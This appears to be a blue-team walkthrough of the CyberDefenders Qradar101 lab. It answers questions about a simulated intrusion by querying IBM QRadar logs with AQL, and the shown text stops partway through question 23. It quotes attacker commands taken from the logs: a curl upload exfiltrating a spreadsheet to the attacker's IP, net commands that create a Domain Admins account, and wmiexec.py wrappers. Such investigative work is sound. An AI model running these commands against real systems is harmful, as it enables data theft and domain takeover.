# Qradar101: IBM QRadar SIEM Investigation (CyberDefenders)

> A full incident investigation done entirely from the IBM QRadar console: Windows Security, Sysmon, PowerShell, Suricata and Zeek logs, queried with AQL.

| | |
|---|---|
| **Platform** | [CyberDefenders](https://cyberdefenders.org/) |
| **Lab** | Qradar101 |
| **Category** | Threat Hunting / SIEM / Blue Team |
| **Tools** | IBM QRadar (Log Activity, Offenses, Admin), AQL |
| **Data sources** | Windows Security, Sysmon, PowerShell, Suricata, Zeek (conn, http) |
| **Questions** | 24 |
| **Full walkthrough with screenshots** | [`walkthrough/Qradar101-Walkthrough.pdf`](walkthrough/Qradar101-Walkthrough.pdf) |

---

## Table of contents

1. [Scenario](#scenario)
2. [What we found (summary)](#what-we-found-summary)
3. [Evidence set](#evidence-set)
4. [How to drive the QRadar console](#how-to-drive-the-qradar-console)
5. [Answers at a glance](#answers-at-a-glance)
6. [Step-by-step solutions](#step-by-step-solutions)
   - [Phase 1: Orienting in the SIEM (Q1-Q3)](#phase-1-orienting-in-the-siem)
   - [Phase 2: Finding the adversary (Q4-Q6)](#phase-2-finding-the-adversary)
   - [Phase 3: The first victim (Q7-Q9)](#phase-3-the-first-victim)
   - [Phase 4: Reaching for the servers (Q10-Q12)](#phase-4-reaching-for-the-servers)
   - [Phase 5: Tradecraft in detail (Q13-Q17)](#phase-5-tradecraft-in-detail)
   - [Phase 6: Taking the domain and the file (Q18-Q21)](#phase-6-taking-the-domain-and-the-file)
   - [Phase 7: Attribution (Q22-Q24)](#phase-7-attribution)
7. [Unified attack timeline](#unified-attack-timeline)
8. [Indicators of compromise](#indicators-of-compromise)
9. [MITRE ATT&CK mapping](#mitre-attck-mapping)
10. [Detection ideas](#detection-ideas)
11. [Lessons learned / traps](#lessons-learned--traps)
12. [Repository structure](#repository-structure)
13. [Credits & disclaimer](#credits--disclaimer)

---

## Scenario

A financial company running the Active Directory domain `hackdefend.local` was compromised over two days in **November 2020**, and the company suspects **an insider helped the intruder**. Every log was forwarded to an **IBM QRadar** SIEM: Windows Security, Sysmon and PowerShell events from five workstations and the domain controller, Suricata IDS alerts, and Zeek connection/HTTP records from a Security Onion sensor.

The goal is to investigate from the QRadar console alone and identify the attacker's server, the first victim, every touched host, the tools used, the exfiltrated file, and the name that ties the intrusion to someone inside.

## What we found (summary)

- **8 Nov 2020, evening:** finance user `nour` on `HD-FIN-03` (192.168.10.15) downloads `important_instructions.docx` in Firefox while connected to Office 365. Word opens it, and within a minute `FSETPBEUsIek.exe` runs and calls out to **192.20.80.25**.
- The implant injects into `notepad.exe`, drops a VBScript, and gives the attacker PowerShell. They search for `project48-transactions.xlsx`, check for Sysmon, and **ping-sweep** `192.168.10.0` and `192.168.20.0`.
- **9 Nov 2020, morning:** the attacker returns with **domain Administrator** credentials and uses **Impacket `wmiexec.py`** from the first victim against the domain controller. They check PowerShell logging policy, create the account **`rambo`**, add it to **Domain Admins**, plant a second Metasploit payload with a **Run key**, then move to `HD-FIN-02` and `MGNT-01`.
- On `HD-FIN-02` they upload **`sami.xlsx`** to their server with **curl** (HTTP PUT, `201 Created`), then run deletion commands for it on `HD-FIN-02` and `MGNT-01`.
- The only employee name in the attacker's commands is **Sami**.

## Evidence set

| Log source (as named in QRadar) | Type | Content |
|---|---|---|
| `DC ` (note the trailing space) | Windows Security Event Log | Domain controller, 192.168.20.20 (Security, Sysmon, PowerShell) |
| `HD-FIN-03` | Windows Security Event Log | Finance workstation, 192.168.10.15 |
| `HD-FIN-02` | Windows Security Event Log | Finance workstation, 192.168.10.29 |
| `HD-IT-01` | Windows Security Event Log | IT workstation, 192.168.11.11 |
| `HD-HR-02` | Windows Security Event Log | HR workstation, 192.168.12.12 |
| `MGNT-01` | Windows Security Event Log | Management workstation, 192.168.13.11 |
| `SO-Suricata` | Suricata | IDS alerts, sensor 192.168.20.26 |
| `Zeek_conn` | zeek_conn | One record per network connection |
| `Zeek_HTTP` | zeek_http | One record per HTTP request |

The incident window holds **72,957 events** between 8 Nov 2020 22:20:54 and 10 Nov 2020 14:07:55. Attacker activity falls between 8 Nov 22:28 and 9 Nov 10:43.

## How to drive the QRadar console

The lab opens on **Log Activity** with the time range 11/8/2020 12:00 AM to 11/11/2020 12:00 AM. The **Offenses** and **Admin** tabs are reached by loading `/console/`.

Log Activity offers three ways to search, selected by the dropdown left of the search bar:

1. **Quick Filter**: free-text search over payloads.
2. **Add Filter**: one parameter at a time (source IP, log source, custom property).
3. **Advanced Search**: AQL (Ariel Query Language), SQL-like, used for everything below.

### Four AQL habits

1. **Always close with a time range.** Without it, AQL looks only at the last few minutes and returns nothing on 2020 data:
   `START '2020-11-08 00:00' STOP '2020-11-11 00:00'`
2. **Custom properties are columns.** `EventID`, `ImageName`, `"Process CommandLine"`, `SourceImage`, `TargetImage`, `"Target Object"`, `"RULE SID"`, `"Rule Name"`. Names with spaces use double quotes; string values use single quotes.
3. **`UTF8(payload)` is the raw event.** When no property carries the field, use `UTF8(payload) ILIKE '%text%'` (`%` = any characters, case-insensitive).
4. **`ORDER BY starttime ASC` before reading "first".** Log Activity shows newest first by default.

To read an event in full, **double-click the row** to open Event Details (normalised fields, custom properties, and the raw **Payload Information**). The first open can take 30 seconds or more.

### Things to know about this dataset

- The console displays **UTC**. Sysmon records arrive up to about 15 seconds after the `UtcTime` they carry.
- The **network sensor clock is slow**: Zeek/Suricata `ts` trails console Start Time by about **2 h 51 min**. Always order by QRadar **Start Time**.
- Windows payloads are **cut at about 1 KB**, so long Sysmon process-creation records lose their parent-process fields.
- The `DC ` log source has a **trailing space**: filter with `LOGSOURCENAME(logsourceid)='DC '`.
- For Sysmon events, QRadar sets **Source IP and Destination IP both to the reporting host**. The real destination is inside the payload (`DestinationIp:`).

## Answers at a glance

| # | Question | Answer |
|---|---|---|
| 1 | How many log sources available? | `15` |
| 2 | IDS software used to monitor the network | `Suricata` |
| 3 | Domain name used in the network | `HACKDEFEND.local` |
| 4 | IP communicating with the malicious server ending in "20" | `192.168.20.20` |
| 5 | SID of the most frequent alert rule | `2027865` |
| 6 | Attacker's IP address | `192.20.80.25` |
| 7 | Name of the project the attacker searched for | `project48` |
| 8 | IP of the first infected machine | `192.168.10.15` |
| 9 | Username of the infected employee on 192.168.10.15 | `nour` |
| 10 | Which logging was the attacker checking? | `powershell` |
| 11 | Second system targeted to cover up the employee | `MGNT-01` |
| 12 | First malicious connection to the DC (Start Time, `hh:mm:ss`) | `11:14:10` |
| 13 | MD5 of the malicious file | `9D08221599FCD9D35D11F9CBD6A0DEA3` |
| 14 | MITRE persistence technique ID | `T1547.001` |
| 15 | Protocol used for host discovery | `icmp` |
| 16 | Email service used by the company | `office365` |
| 17 | Malicious file used for initial infection | `important_instructions.docx` |
| 18 | New account added by the attacker | `Rambo` |
| 19 | PID of the process that performed injection | `7384` |
| 20 | Tool used for lateral movement | `wmiexec.py` |
| 21 | Tool used for exfiltration | `curl` |
| 22 | Other legitimate domain admin besides Administrator | `Adam` |
| 23 | Network address of scanned segment containing the DC | `192.168.20.0` |
| 24 | Employee who hired the attacker | `Sami` |

---

## Step-by-step solutions

> Every query below runs in **Log Activity > Advanced Search**. Screenshots for each step are in the [PDF walkthrough](walkthrough/Qradar101-Walkthrough.pdf) and in `screenshots/` (e.g. `screenshots/q01.png`).

---

## Phase 1: Orienting in the SIEM

### Q1: How many log sources available?

**Goal:** find what is *configured*, not just what sent events.

**Steps**
1. Open the **Admin** tab, then **Data Sources > Log Sources**.
2. Read the status line at the bottom: **Displaying 1 to 15 of 15 items**.

**Findings**
- 11 Windows hosts (DC, finance/HR/IT/management workstations, `User10-HD-10`), 1 `pfSense-Firewall`, and 3 sensor feeds (`SO-Suricata`, `Zeek_conn`, `Zeek_HTTP`) that share identifier `192.168.20.26`, a single Security Onion sensor.
- Several hosts and the firewall stopped sending before the incident window, so their absence later is expected.

> **Trap:** grouping events by log source in Log Activity also returns 15 rows, but that is a different 15 (9 configured sources plus 6 QRadar internal sources). Only the Admin tab states what is configured.

![Q1](screenshots/q01.png)

**Answer: `15`**

---

### Q2: What is the IDS software used to monitor the network?

```sql
SELECT LOGSOURCETYPENAME(devicetype) AS "Log Source Type",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       COUNT(*) AS "Events"
FROM events
GROUP BY devicetype, logsourceid
ORDER BY "Events" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings**
- `zeek_conn` / `zeek_http` are passive network metadata; Windows hosts are endpoint telemetry.
- The only detection engine is **Suricata** (log source `SO-Suricata`, 109 events). Rule names start with `ET` (Emerging Threats), and the rule ID is extracted into `"RULE SID"` and `"Rule Name"`.

![Q2](screenshots/q02.png)

**Answer: `Suricata`**

---

### Q3: What is the domain name used in the network?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       UTF8(payload) AS "Payload"
FROM events
WHERE EventID='4624'
ORDER BY starttime ASC
LIMIT 5
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Steps:** double-click the first row and read **Payload Information**.

**Findings**
- `Computer=DC.hackdefend.local` is the FQDN; `Account Domain: HACKDEFEND` is the NetBIOS form.
- `OriginatingComputer=192.168.20.20` identifies the domain controller.
- Row 2 comes from `HD-FIN-03.hackdefend.local` (192.168.10.15).

![Q3](screenshots/q03.png)

**Answer: `HACKDEFEND.local`**

---

## Phase 2: Finding the adversary

### Q4: Multiple IPs were communicating with the malicious server. One ends with "20". Provide the full IP.

**Step 1: identify the malicious server from IDS alerts**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       sourceip AS "Source IP",
       destinationip AS "Destination IP",
       "RULE SID",
       "Rule Name"
FROM events
WHERE LOGSOURCENAME(logsourceid)='SO-Suricata'
  AND "Rule Name" ILIKE '%MALWARE%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

Two alerts for `ET MALWARE Possible Metasploit Payload Common Construct Bind_API (from server)`, both **sourced from `192.20.80.25`**, first to 192.168.10.15 (8 Nov), then to 192.168.20.20 (9 Nov).

**Step 2: who connected to that server (Zeek)**

```sql
SELECT sourceip AS "Source IP",
       destinationport AS "Destination Port",
       COUNT(*) AS "Connections"
FROM events
WHERE LOGSOURCENAME(logsourceid)='Zeek_conn'
  AND destinationip='192.20.80.25'
GROUP BY sourceip, destinationport
ORDER BY "Connections" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Internal source | Port | Connections |
|---|---|---|
| 192.168.20.20 | 448 | 2,192 |
| 192.168.10.15 | 449 | 592 |
| 192.168.20.20 | 25 | 29 |
| 192.168.10.29 | 8000 | 1 |

**Step 3 (optional): read the connection state**

Add `"connection state"` to the SELECT and GROUP BY. Almost everything is `REJ` or `S0`: failed call-backs on a timer. A large connection count measures **persistence, not activity**.

![Q4a](screenshots/q04a.png) ![Q4b](screenshots/q04b.png)

**Answer: `192.168.20.20`**

---

### Q5: What is the SID of the most frequent alert rule?

```sql
SELECT "RULE SID",
       "Rule Name",
       COUNT(*) AS "Alerts"
FROM events
WHERE LOGSOURCENAME(logsourceid)='SO-Suricata'
GROUP BY "RULE SID", "Rule Name"
ORDER BY "Alerts" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** 9 rules produce all 109 alerts.

| SID | Rule | Alerts |
|---|---|---|
| **2027865** | ET INFO Observed DNS Query to .cloud TLD | **72** |
| 2009702 | ET POLICY DNS Update From External net | 18 |
| (scan rule) | ET SCAN Behavioral Unusual Port 135 traffic | 10 |

The intrusion-relevant rules are rare: 2025644 (Metasploit), 2027202 / 2025701 / 2027179 (PowerShell, executable and shell over SMB), 2013028 and 2027254 (curl User-Agent and XLSX request to a bare IP). **Alert volume is not alert value.**

![Q5](screenshots/q05.png)

**Answer: `2027865`**

---

### Q6: What is the attacker's IP address?

**Goal:** confirm the attacker from a second, independent source: QRadar **Offenses**.

**Steps**
1. Open the **Offenses** tab, then **All Offenses**. The list shows *No results were returned*.
2. **Trap:** the default view applies *Exclude Hidden Offenses* and *Exclude Closed Offenses*, and every offense here is closed.
3. Click **Clear Filter** next to *Exclude Closed Offenses*. **26 offenses** appear.
4. **Offense 3, "Excessive Firewall Denies Between Hosts"** has source **192.20.80.25**, Local (250) destinations and 1,071 events starting **Oct 23, 2020 4:27:03 PM**, which is 16 days before the intrusion.

![Q6a](screenshots/q06a.png) ![Q6b](screenshots/q06b.png)

**Answer: `192.20.80.25`**

---

## Phase 3: The first victim

### Q7: What is the name of the project the attacker searched for?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       QIDNAME(qid) AS "Event Name",
       username AS "Username"
FROM events
WHERE UTF8(payload) ILIKE '%project%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** 4 of 72,957 events, all on `HD-FIN-03` within a minute: 2 × *Pipeline Execution Details For Command Line* (PowerShell event 800) and 2 × *Module Logging Command Invocation* (4103, user `nour`).

Open the first event and read the payload:

```powershell
Get-ChildItem -Path C:\Users\nour.HACKDEFEND -Filter project48-transactions.xlsx -Recurse -ErrorAction SilentlyContinue -Force
```

Forty-two seconds later the search is repeated with the filter relaxed to the bare project name.

![Q7a](screenshots/q07a.png) ![Q7b](screenshots/q07b.png)

**Answer: `project48`**

---

### Q8: What is the IP address of the first infected machine?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       QIDNAME(qid) AS "Event Name",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       sourceip AS "Source IP",
       SourceImage,
       TargetImage
FROM events
WHERE CATEGORYNAME(highlevelcategory)='Suspicious Activity'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** 11 events, all Sysmon event 8 (**CreateRemoteThread**).
- 10 are `VMwareResolutionSet.exe` into `csrss.exe`: **benign VMware Tools noise**.
- The 5th, at **10:35:48 PM** on `HD-FIN-03`: `C:\Users\nour.HACKDEFEND\FSETPBEUsIek.exe` injecting into `C:\Windows\SysWOW64\notepad.exe`.
- The first Metasploit alert (10:30:49 PM) targeted 192.168.10.15 hours before the one on the DC.

![Q8](screenshots/q08.png)

**Answer: `192.168.10.15`**

---

### Q9: What is the username of the infected employee using 192.168.10.15?

```sql
SELECT username AS "Username",
       COUNT(*) AS "Events"
FROM events
WHERE sourceip='192.168.10.15'
  AND username IS NOT NULL
GROUP BY username
ORDER BY "Events" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** `nour` (127 events) leads, ahead of `Administrator` (18) and `LOCAL SERVICE` (17).
- `DWM-1`, `UMFD-0`, `UMFD-1` are built-in Windows session accounts.
- `Administrator` and `rambo` appear because DC logons *originating from* 192.168.10.15 take that Source IP: the attacker using other accounts from the first victim.
- The profile path `C:\Users\nour.HACKDEFEND` confirms the interactive user.

![Q9](screenshots/q09.png)

**Answer: `nour`**

---

## Phase 4: Reaching for the servers

### Q10: What logging was the attacker checking to see if enabled?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND ("Process CommandLine" ILIKE '%logging%' OR ImageName='reg.exe')
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** two process creations on the DC on 9 Nov, 21 seconds apart:

```
cmd.exe /Q /c reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
```

Both keys configure **PowerShell** logging. (The attacker did not check `ModuleLogging`, which is why the `project48` search was captured.)

> **Wrong answer to avoid:** the `Get-Process | Where-Object {$_.ProcessName -eq "Sysmon"}` check at 22:55 is a *process* check, not a *logging setting* check.

Note the `1> \\127.0.0.1\ADMIN$\__...` wrapper: it is the fingerprint of `wmiexec.py` (see Q20).

![Q10](screenshots/q10.png)

**Answer: `powershell`**

---

### Q11: Name of the second system the attacker targeted to cover up the employee?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND ("Process CommandLine" ILIKE '% del %'
       OR "Process CommandLine" ILIKE '% rm %'
       OR "Process CommandLine" ILIKE '% erase %')
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Time (9 Nov) | Host | Command |
|---|---|---|
| 10:30:44 | **HD-FIN-02** | `del sami.xlsx` |
| 10:42:38 | **MGNT-01** | `rm sami.xlsx` (not a cmd.exe built-in) |
| 10:42:59 | MGNT-01 | `del sami.xlsx` |

First system: HD-FIN-02. **Second: MGNT-01.** Logs show the commands *started*, not whether they succeeded.

![Q11](screenshots/q11.png)

**Answer: `MGNT-01`**

---

### Q12: When was the first malicious connection to the domain controller? (`hh:mm:ss`, Start Time as displayed, no AM/PM)

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       ImageName,
       QIDNAME(qid) AS "Event Name"
FROM events
WHERE EventID='3'
  AND UTF8(payload) ILIKE '%DestinationIp: 192.168.20.20%'
ORDER BY starttime ASC
LIMIT 10
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

> **Trap:** for Sysmon events, QRadar's Destination IP is the reporting host, so filter on `DestinationIp:` in the payload.

**Findings:** every row is `HD-FIN-03` / `notepad.exe` (the injected process). Earliest: **Nov 8, 2020, 11:14:10 PM**. Payload: `ProcessId: 3828, Image: ...\SysWOW64\notepad.exe, User: HACKDEFEND\nour, SourceIp: 192.168.10.15, DestinationIp: 192.168.20.20, DestinationPort: 389 (ldap)`.

**Three clocks on one event:** Start Time 11:14:10 (the answer), Log Source Time 11:14:05, Sysmon `UtcTime` 23:14:02.

![Q12a](screenshots/q12a.png) ![Q12b](screenshots/q12b.png)

**Answer: `11:14:10`**

---

## Phase 5: Tradecraft in detail

### Q13: What is the MD5 hash of the malicious file?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       QIDNAME(qid) AS "Event Name"
FROM events
WHERE EventID='15'
  AND LOGSOURCENAME(logsourceid)='HD-FIN-03'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Steps**
1. 9 events return. 7 are named `Information` (other providers reusing ID 15); **2 are `FileCreateStreamHash`** at 10:29:30 PM.
2. Open the one whose `TargetFilename` is the bare document path:
   `Image: ...\firefox.exe`, `TargetFilename: C:\Users\nour.HACKDEFEND\Downloads\important_instructions.docx`, `Hash: MD5=9D08221599FCD9D35D11F9CBD6A0DEA3`.

> **Trap:** the second event is for `important_instructions.docx:Zone.Identifier` (MD5 starts `BA06C3B7`), the hash of the Mark-of-the-Web stream, *not* the document.

SHA256: `C7738E24AFDE6DE31DD2E9F8E57305EF3F04164608E6B2CDB93B1BDE0EDA3863`

![Q13a](screenshots/q13a.png) ![Q13b](screenshots/q13b.png)

**Answer: `9D08221599FCD9D35D11F9CBD6A0DEA3`**

---

### Q14: What is the MITRE persistence technique ID used by the attacker?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       ImageName,
       "Target Object",
       "Target Details"
FROM events
WHERE EventID IN ('12','13','14')
  AND "Target Object" ILIKE '%CurrentVersion\Run%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** one event, **9 Nov 9:53:39 AM on the DC**: `powershell.exe` set
`HKU\.DEFAULT\Software\Microsoft\Windows\CurrentVersion\Run\SsGHOMcjsj` to `C:\Windows\TEMP\PjvQTe.vbs`.

- Random value and script names point to a Metasploit-style persistence script.
- `QIaObCCH.exe` relaunches from `C:\Windows\Temp\rad*.tmp` about every 40 seconds.
- Sysmon's rule name reads `T1060,RunKey`, the old ID. The current technique is **Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder = T1547.001**.

![Q14](screenshots/q14.png)

**Answer: `T1547.001`**

---

### Q15: What protocol is used to perform host discovery?

```sql
SELECT PROTOCOLNAME(protocolid) AS "Protocol",
       COUNT(*) AS "Connections",
       UNIQUECOUNT(destinationip) AS "Distinct Destinations"
FROM events
WHERE LOGSOURCENAME(logsourceid)='Zeek_conn'
  AND sourceip='192.168.10.15'
  AND INCIDR('192.168.0.0/16', destinationip)
GROUP BY protocolid
ORDER BY "Distinct Destinations" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Protocol | Connections | Distinct destinations |
|---|---|---|
| **ICMP** | 33 | **31** (about 1 each) |
| UDP | 312 | 4 |
| TCP | 349 | 2 |

One source reaching many hosts, about once each, is the shape of a **ping sweep**.

![Q15](screenshots/q15.png)

**Answer: `icmp`**

---

### Q16: What is the email service used by the company? (one word)

**Step 1: DNS queries (Sysmon 22)**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       QIDNAME(qid) AS "Event Name"
FROM events
WHERE EventID='22'
  AND (UTF8(payload) ILIKE '%outlook%'
       OR UTF8(payload) ILIKE '%office%'
       OR UTF8(payload) ILIKE '%gmail%'
       OR UTF8(payload) ILIKE '%mail.%')
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

Open the first row (HD-FIN-03, 10:28:47 PM): `QueryName: sfeur.loki.delve.office.com`, `Image: ...\firefox.exe`. No Google or third-party mail domains appear.

**Step 2: narrow to mail using Exchange Online ranges**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       sourceip AS "Source IP",
       destinationip AS "Destination IP",
       destinationport AS "Destination Port"
FROM events
WHERE LOGSOURCENAME(logsourceid)='Zeek_conn'
  AND INCIDR('40.96.0.0/13', destinationip)
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

Two connections from 192.168.10.15 to port 443; the first, to `40.101.92.178`, is at 10:29:08 PM, 22 seconds before the download.

> **Caveats:** this is an **inference**, since the logs do not contain the email. Port 25 traffic is **not** mail: all 29 connections are the DC's implant calling `192.20.80.25`.

![Q16a](screenshots/q16a.png) ![Q16b](screenshots/q16b.png)

**Answer: `office365`**

---

### Q17: What is the name of the malicious file used for the initial infection?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       ImageName,
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND ImageName IN ('WINWORD.EXE','EXCEL.EXE','POWERPNT.EXE','OUTLOOK.EXE')
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** at **10:30:03 PM** on `HD-FIN-03`:
`"C:\Program Files\Microsoft Office\Office15\WINWORD.EXE" /n "C:\Users\nour.HACKDEFEND\Downloads\important_instructions.docx" /o ""`.
At 10:31:02 PM `FSETPBEUsIek.exe` starts from the user profile; the Metasploit alert falls at 10:30:49 PM. (The second Office event, Excel `/dde` the next morning, does not name a file.) The parent-process link is by timing and sequence, as parent fields are beyond the 1 KB payload cut.

![Q17](screenshots/q17.png)

**Answer: `important_instructions.docx`**

---

## Phase 6: Taking the domain and the file

### Q18: What is the name of the new account added by the attacker?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       QIDNAME(qid) AS "Event Name",
       username AS "Username",
       AccountName
FROM events
WHERE EventID='4720'
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** one event, **9 Nov 9:27:27 AM** on the DC: `Administrator` created **`rambo`**.

**How it was done (process creation):**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND "Process CommandLine" ILIKE '%/add%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Time | Command |
|---|---|
| 9:27:27 | `net1 user rambo not_expandable /ADD /DOMAIN` (password in clear text) |
| 9:27:38 | `net1 group "Domain Admins" username /ADD /DOMAIN` (placeholder left unedited) |
| 9:28:00 | `net group "Domain Admins" rambo /ADD /DOMAIN` |

![Q18](screenshots/q18.png)

**Answer: `Rambo`**

---

### Q19: What is the PID of the process that performed injection?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       SourceImage,
       TargetImage
FROM events
WHERE EventID='8'
  AND ImageName <> 'VMwareResolutionSet.exe'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

One event remains (HD-FIN-03, 10:35:48 PM). Open it:

```
SourceProcessId: 7384  SourceImage: C:\Users\nour.HACKDEFEND\FSETPBEUsIek.exe
TargetProcessId: 3828  TargetImage: C:\Windows\SysWOW64\notepad.exe
NewThreadId: 3852      StartAddress: 0x00000000068F0000   StartModule: -
```

> **Trap:** the question asks for the process that **performed** the injection (the *source*, 7384), not the target, 3828.

![Q19a](screenshots/q19a.png) ![Q19b](screenshots/q19b.png)

**Answer: `7384`**

---

### Q20: What is the name of the tool used for lateral movement?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND LOGSOURCENAME(logsourceid)='DC '
  AND ImageName='cmd.exe'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Findings:** the first ten commands share one wrapper:

```
cmd.exe /Q /c cd \ 1> \\127.0.0.1\ADMIN$\__1604913874.5822518 2>&1
```

This is the signature of **Impacket's `wmiexec.py`**: `/Q` echo off, `/c` run once, `1>` output redirected to the target's `ADMIN$` share, `2>&1` errors too. The file name `__<unix timestamp>` is a **session identifier**, and one per target is visible:

| Session ID | Host |
|---|---|
| `__1604913874.5822518` | DC |
| `__1604917392.4554174` | HD-FIN-02 |
| `__1604917981.0572538` | MGNT-01 |

At 9:24:40 AM `Administrator` logs on over the network from 192.168.10.15, the first victim.

![Q20](screenshots/q20.png)

**Answer: `wmiexec.py`**

---

### Q21: Attacker exfiltrated one file. What is the name of the tool used for exfiltration?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND "Process CommandLine" ILIKE '%192.20.80.25%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

**Finding:** the only command naming the attacker's server, at **10:30:02 AM on HD-FIN-02**:
`cmd.exe /Q /c curl -X PUT --upload-file sami.xlsx http://192.20.80.25:8000`

**Network corroboration (Zeek HTTP):**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       sourceip AS "Source IP",
       destinationport AS "Destination Port",
       "HTTP Method",
       URI,
       user_agent
FROM events
WHERE LOGSOURCENAME(logsourceid)='Zeek_HTTP'
  AND destinationip='192.20.80.25'
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

One request: **PUT `/sami.xlsx`** from 192.168.10.29, port 8000, user agent `curl/7.55.1`, 43,062 bytes, response **201 Created**. Suricata also flagged it (SID 2013028 curl User-Agent Outbound, and SID 2027254 Dotted Quad Host XLSX Request).

![Q21](screenshots/q21.png)

**Answer: `curl`**

---

## Phase 7: Attribution

### Q22: Who is the other legitimate domain admin other than the Administrator?

```sql
SELECT username AS "Username",
       COUNT(*) AS "Privileged Logons"
FROM events
WHERE EventID='4672'
  AND LOGSOURCENAME(logsourceid)='DC '
  AND username IS NOT NULL
GROUP BY username
ORDER BY "Privileged Logons" DESC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Account | Privileged logons | Verdict |
|---|---|---|
| Administrator | 16 | Excluded by the question |
| **Adam** | 2 | Remaining candidate |
| rambo | 1 | Attacker-created at 9:27 AM on 9 Nov |

Adam's logons (evening of 8 Nov) show `SeEnableDelegationPrivilege`, `SeLoadDriverPrivilege` and `SeTakeOwnershipPrivilege`, and the account also appears in 12 more 4672 events on `HD-IT-01`. This is **an inference by elimination**; group membership itself should be checked in the directory.

![Q22](screenshots/q22.png)

**Answer: `Adam`**

---

### Q23: The attacker scanned host addresses 1-30 in multiple network segments. What is the network address of the scanned segment containing the domain controller?

**Step 1: ICMP connections from the first victim**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       sourceip AS "Source IP",
       destinationip AS "Destination IP",
       PROTOCOLNAME(protocolid) AS "Protocol"
FROM events
WHERE LOGSOURCENAME(logsourceid)='Zeek_conn'
  AND sourceip='192.168.10.15'
  AND PROTOCOLNAME(protocolid)='ICMP'
  AND INCIDR('192.168.0.0/16', destinationip)
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

